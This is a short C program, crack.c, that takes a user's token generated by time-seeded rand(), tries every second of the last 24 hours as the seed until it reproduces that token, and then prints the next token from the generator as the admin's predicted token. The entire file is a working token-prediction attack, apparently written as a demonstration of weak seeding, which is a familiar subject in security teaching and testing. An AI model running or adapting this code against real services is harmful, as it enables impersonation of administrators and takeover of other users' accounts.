// crack.c: given alice's token, find the time seed and predict the admin's token.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

static void token(char *out) {
    sprintf(out, "%08x%08x%08x%08x", rand(), rand(), rand(), rand());
}

int main(int argc, char **argv) {
    if (argc != 2) {
        fprintf(stderr, "usage: %s <alice's token>\n", argv[0]);
        return 2;
    }
    clock_t c0 = clock();
    unsigned now = (unsigned)time(NULL), tries = 0;
    char t[40];
    // try every second of the last 24 hours as the seed
    for (unsigned s = now; s > now - 86400; --s) {
        tries++;
        srand(s);
        token(t);
        if (strcmp(t, argv[1]) == 0) {
            token(t);   // the next token from the same generator
            printf("seed found: %u (%u seconds ago, %u tries)\n", s, now - s, tries);
            printf("predicted admin token:  %s\n", t);
            return 0;
        }
    }
    printf("not found: tried all %u seeds of the last 24 hours in %.0f ms\n",
           tries, 1000.0 * (clock() - c0) / CLOCKS_PER_SEC);
    return 1;
}
